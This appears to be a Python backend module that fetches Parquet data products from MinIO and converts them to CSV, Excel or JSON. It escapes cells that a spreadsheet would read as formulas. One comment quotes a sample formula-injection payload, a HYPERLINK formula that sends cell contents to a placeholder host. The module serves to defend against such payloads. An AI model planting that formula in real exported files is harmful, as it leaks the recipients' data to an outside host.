"""Read a data product's Parquet file from MinIO and convert it to a download format.

Shared by the exposed-data-product download and the dataspace transfer worker.
"""

import io
import os

import numpy as np
import pandas as pd
from minio.error import S3Error

from utils.minio import client

# Cell values starting with any of these are interpreted as formulas by
# Excel/Sheets/LibreOffice when a CSV is opened. A cell such as
# `=HYPERLINK("http://x/?"&A1,"click")` executes on open. Prefixing with a
# single quote keeps the cell text (and thus visible) without changing the
# value being exported. The source rows come from whoever filled the data
# product, so every CSV export runs through this. Leading blanks do
# not protect a cell (spreadsheets trim them on import), so the check also
# looks past any whitespace.
CSV_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def sanitize_csv_cell(value):
    if isinstance(value, str) and (
        value.startswith(CSV_FORMULA_PREFIXES) or value.lstrip().startswith(CSV_FORMULA_PREFIXES)
    ):
        return "'" + value
    return value


def _text_column(series):
    """Whether a column holds text a spreadsheet would read as a formula."""
    dtype = series.dtype
    return (
        pd.api.types.is_object_dtype(dtype)
        or isinstance(dtype, pd.CategoricalDtype)
        or pd.api.types.is_string_dtype(dtype)
    )


def _unique_names(names):
    """``names`` with any repeat made distinct by a numbered suffix, in order.

    Sanitising can make two headers equal ("=1" and "'=1"), and a reader of
    the file could not tell the two apart.
    """
    seen = {}
    unique = []
    for name in names:
        candidate = name
        while candidate in seen:
            seen[name] += 1
            candidate = f"{name} ({seen[name]})"
        seen.setdefault(name, 1)
        seen[candidate] = seen.get(candidate, 1)
        unique.append(candidate)
    return unique


def sanitize_dataframe_for_csv(df):
    """Copy of ``df`` with formula-injection-prone string cells neutralized.

    Text columns are touched (object, string and categorical dtypes); a
    numeric column's values are written as plain digits regardless of sign,
    so a legitimate negative number never needs escaping. The header row is a
    row of the file too, so column names get the same treatment.
    """
    sanitized = df.copy()
    for col in sanitized.columns:
        if _text_column(sanitized[col]):
            sanitized[col] = sanitized[col].astype(object).map(sanitize_csv_cell)
    sanitized.columns = _unique_names([sanitize_csv_cell(col) for col in sanitized.columns])
    return sanitized


def _formulas_as_text(writer):
    """Store every formula cell of the workbook as plain text.

    A workbook has no CSV-style prefix problem: openpyxl turns only a string
    that starts with "=" into a formula, and every other value is written with
    its own type. Nothing in an export is meant to be a formula, so each such
    cell (header or value) becomes a text cell with the exact source text,
    without the quote the CSV needs.
    """
    for sheet in writer.sheets.values():
        for row in sheet.iter_rows():
            for cell in row:
                if cell.data_type == "f":
                    cell.data_type = "s"


def get_file_from_minio(dp_owner_id, dp_name):
    try:
        bucket_name = os.getenv("DATA_PRODUCTS_BUCKET", "data-products")
        prefix = f"{dp_owner_id}/{dp_name}/"
        objects = client.list_objects(bucket_name, prefix=prefix, recursive=True)
        for obj in objects:
            if obj.object_name.lower().endswith(".parquet"):
                return obj.object_name
        return None
    except S3Error:
        return None


def convert_parquet_to_format(parquet_data, output_format):
    df = pd.read_parquet(io.BytesIO(parquet_data))

    if output_format == "csv":
        output = io.StringIO()
        sanitize_dataframe_for_csv(df).to_csv(output, index=False)
        return output.getvalue().encode(), "text/csv"
    elif output_format == "excel":
        df_excel = df.copy()

        if hasattr(df_excel.index, "tz") and df_excel.index.tz is not None:
            df_excel.index = df_excel.index.tz_localize(None)

        for col in df_excel.columns:
            col_data = df_excel[col]

            if pd.api.types.is_datetime64_any_dtype(col_data):
                try:
                    if hasattr(col_data, "dt") and hasattr(col_data.dt, "tz") and col_data.dt.tz is not None:
                        df_excel[col] = col_data.dt.tz_localize(None)
                except (AttributeError, TypeError):
                    df_excel[col] = col_data.astype(str)

            elif any(tz_indicator in str(col_data.dtype).lower() for tz_indicator in ["tz", "utc", "+", "timezone"]):
                try:
                    temp_dt = pd.to_datetime(col_data, errors="coerce")
                    if hasattr(temp_dt, "dt") and hasattr(temp_dt.dt, "tz") and temp_dt.dt.tz is not None:
                        df_excel[col] = temp_dt.dt.tz_localize(None)
                    else:
                        df_excel[col] = temp_dt
                except Exception:
                    df_excel[col] = col_data.astype(str)

            elif pd.api.types.is_complex_dtype(col_data):
                df_excel[col] = col_data.astype(str)

            elif pd.api.types.is_numeric_dtype(col_data):
                df_excel[col] = col_data.replace([np.inf, -np.inf], np.nan)

            elif col_data.dtype == "object":
                sample_str = col_data.dropna().astype(str).head(3)
                if not sample_str.empty and any(
                    any(tz_pattern in str(val) for tz_pattern in ["+", "Z", "UTC", "GMT", "EST", "PST"])
                    for val in sample_str
                ):
                    try:
                        temp_dt = pd.to_datetime(col_data, errors="coerce", utc=True)
                        df_excel[col] = temp_dt.dt.tz_localize(None)
                    except Exception:
                        pass

        for col in df_excel.columns:
            dtype_str = str(df_excel[col].dtype)
            if "datetime64[ns," in dtype_str or "+" in dtype_str:
                try:
                    df_excel[col] = pd.to_datetime(df_excel[col]).dt.tz_localize(None)
                except Exception:
                    df_excel[col] = df_excel[col].astype(str)

        output = io.BytesIO()
        try:
            with pd.ExcelWriter(output, engine="openpyxl") as writer:
                df_excel.to_excel(writer, index=False)
                _formulas_as_text(writer)
        except ValueError as e:
            if "timezone" in str(e).lower():
                for col in df_excel.columns:
                    if pd.api.types.is_datetime64_any_dtype(df_excel[col]):
                        df_excel[col] = df_excel[col].astype(str)
                output = io.BytesIO()
                with pd.ExcelWriter(output, engine="openpyxl") as writer:
                    df_excel.to_excel(writer, index=False)
                    _formulas_as_text(writer)
            else:
                raise e

        return output.getvalue(), "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
    elif output_format == "json":
        return df.to_json(orient="records", date_format="iso").encode(), "application/json"
    elif output_format == "parquet":
        return parquet_data, "application/octet-stream"
    else:
        raise ValueError(f"Unsupported format: {output_format}")


def list_parquet_files(dp_owner_id, dp_name):
    """Every .parquet object of a data product (the transfer worker refuses products with more than one)."""
    bucket_name = os.getenv("DATA_PRODUCTS_BUCKET", "data-products")
    prefix = f"{dp_owner_id}/{dp_name}/"
    objects = client.list_objects(bucket_name, prefix=prefix, recursive=True)
    return [obj.object_name for obj in objects if obj.object_name.lower().endswith(".parquet")]


def _bucket():
    return os.getenv("DATA_PRODUCTS_BUCKET", "data-products")


def object_size(object_name):
    """Size in bytes of one stored data product object."""
    return client.stat_object(_bucket(), object_name).size


def read_object(object_name):
    """The whole content of one stored data product object."""
    response = client.get_object(_bucket(), object_name)
    try:
        return response.read()
    finally:
        response.close()
        response.release_conn()
